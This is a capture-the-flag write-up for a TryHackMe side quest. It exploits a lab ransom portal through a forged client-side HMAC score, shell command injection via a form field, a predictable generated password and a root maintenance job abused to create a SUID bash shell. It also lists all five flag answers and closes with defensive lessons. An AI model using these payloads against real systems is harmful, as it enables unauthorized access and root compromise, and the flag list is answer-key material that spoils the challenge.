---
id: "THM-AOC26-SQ01"
title: "TryHackMe Advent of Cyber 2026 SQ1: The Unwinnable Game"
excerpt: "A trust-boundary analysis of the Cypher Creek ransom portal, from browser-held secrets to unsafe recovery and privileged maintenance workflows."
date: "2027-01-01"
updated: "2027-01-01"
tags: ["WRITEUP", "TRYHACKME", "ADVENT-OF-CYBER-2026", "SIDE-QUEST", "LINUX", "EASY"]
category: "WRITEUP"
platform: "TRYHACKME"
target_os: "LINUX"
difficulty: "EASY"
icon: "Terminal"
author: "0x7CC"
published: true
---

# TryHackMe Advent of Cyber 2026 Side Quest 1: The Unwinnable Game — Full Writeup

## Challenge Overview

**Side Quest 1** is named **The Unwinnable Game**, rated **Easy**, worth **30 points**, and is the opening challenge of the Cypher Creek series. The objective is to recover town files, investigate the ransomware portal, and identify the relay operator behind it.

The challenge contains **5 flags**, all in `THM{...}` format. The core attack chain is: **client-side HMAC forgery → OS command injection → local enumeration → deterministic password cracking → root privilege escalation**.

### Flag Summary

| # | Flag |
|---|---|
| 1 | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | `THM{the_stream_gives_up_its_files}` |
| 3 | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | `THM{same_recipe_every_time}` |
| 5 | `THM{the_yeti_trusted_too_soon}` |

The above flags are consistently recorded across multiple writeup repositories.


## Reconnaissance

Start with a full port scan:

```bash
nmap -sC -sV -p- --min-rate 2000 -oN scan.txt <TARGET_IP>
```

Two services are discovered: **SSH (22)** and a web application on **port 31337**, with the page title "Cypher Creek Ransom Portal" and the service identified as Werkzeug/Python. The Werkzeug fingerprint indicates the backend is a Flask application, meaning session cookies are signed but readable, and the logic likely relies on client-side validation.


## Flag 1: Client-Side HMAC Forgery

### Discovering the Vulnerability

Accessing `http://<TARGET_IP>:31337` reveals a whack-a-mole style game where winning is supposed to restore the files. Viewing the page source shows it loads two JavaScript files:

```bash
curl -s http://<TARGET_IP>:31337/static/game.js
curl -s http://<TARGET_IP>:31337/static/sha256.js
```

`game.js` reveals the critical flaw: the score is signed with HMAC-SHA256, but the secret key is hardcoded in the client-side JavaScript:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The score and signature are POSTed to `/api/score` in the format `{score, sig}`. Since the secret is visible in the client, any score can be forged.

### Exploiting the Vulnerability

Use Python to compute a valid HMAC signature and submit an arbitrary high score:

```python
import hmac, hashlib, requests

URL = "http://<TARGET_IP>:31337"
SECRET = b"yeti-loves-round-numbers"
s = requests.Session()
s.get(URL)

score = 9999
sig = hmac.new(SECRET, str(score).encode(), hashlib.sha256).hexdigest()
r = s.post(f"{URL}/api/score", json={"score": score, "sig": sig})
```

The server validates the signature (using its own secret), accepts the score, and sets a session cookie marking the user as a winner. Visiting `/vault` with that session reveals **Flag 1**:

```bash
curl -b cookies.txt http://<TARGET_IP>:31337/vault
```

> **Key Point**: Win status is tracked via session cookie, so the `/vault` request must be made within the same session.


## Flag 2: OS Command Injection

### Discovering the Vulnerability

The vault page includes a "File Recovery" feature: entering a household name causes the server to "restore" the corresponding file. Trying a simple SQL injection produces an error message that reveals the underlying command:

```
Command '/opt/cypher-stream/recover.sh ' OR 1=1' returned non-zero exit status 2.
```

This indicates the server is concatenating user input into a shell command.

### Exploiting the Vulnerability

Inject a command using `;` or `&`:

```bash
curl -b cookies.txt -X POST http://<TARGET_IP>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; id"
```

The response returns the output of `id`, confirming command execution as the **relay** user. Further enumeration reveals **Flag 2** in the relay user's home directory or related paths.


## Flag 3: Local Enumeration and Source Code Comments

After gaining command execution, enumerate the filesystem. An unusual directory `/opt/cypher-stream/` is found, containing the third flag.

Viewing the contents of `recover.sh` reveals a developer comment containing **Flag 3**:

```
THM{the_key_was_hiding_in_the_comments}
```

Additionally, the `relay` user's shell history maps out the next steps, and a scoped `grep` can locate the flag without scanning the entire filesystem.


## Flag 4: Deterministic Password Cracking

### Discovering the Password Generation Logic

In `/opt/cypher-stream/`, a file named `keygen.py` is found, revealing the password rotation scheme for the `operator` account:

```python
ROTATION_SALT = "ransommit-cypher-2026"
```

The password generation is completely deterministic: taking the hostname plus the salt, computing SHA256, and taking the first 16 characters:

```bash
echo -n "$(hostname)ransommit-cypher-2026" | sha256sum | cut -c1-16
```

### Lateral Movement to Operator

Use the generated password to switch to the `operator` user:

```bash
su operator
# Enter the generated password
```

After successful switching, **Flag 4** is found in the operator's home directory or related files.


## Flag 5: Root Privilege Escalation

### Discovering the Privileged Maintenance Job

The `/opt/cypher-stream/relay-maintenance-runner.py` file is owned by **root** and runs as a background loop. Its logic is: periodically scan the `/home/operator/maintenance/` directory, executing any files found there as **root**:

```python
subprocess.run(["/bin/bash", path], timeout=10)
```

The `operator` user has write access to that directory, and the runner trusts those files simply because they are owned by operator.

### Exploiting the Vulnerability

Drop a script in the maintenance directory that creates a SUID copy of bash:

```bash
cat > /home/operator/maintenance/rootshell.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /home/operator/maintenance/rootshell.sh
```

Wait a few seconds for the root runner to pick it up and execute it. Then run:

```bash
/tmp/rootbash -p
whoami
# root
```

After obtaining the root shell, **Flag 5** is located in the root directory or final target location.

> **Note**: The maintenance runner deletes the executed file after running it (`os.remove(path)`), so the script only needs to exist briefly.


## Defensive Takeaways

1. **Never trust client-side validation**: HMAC keys should never be hardcoded in frontend JavaScript. Score verification logic must be completed on the server side, with keys stored securely on the server.
2. **Command injection**: Never concatenate user input into shell commands. Use parameterized calls or strict allowlists.
3. **Deterministic passwords**: Password generation based on hostname and fixed salt is predictable. Password rotation should use cryptographically secure random sources.
4. **Privileged maintenance jobs**: Root-run scheduled tasks must strictly validate the source and content of executed files. Do not trust files simply because a low-privileged user can write to the directory.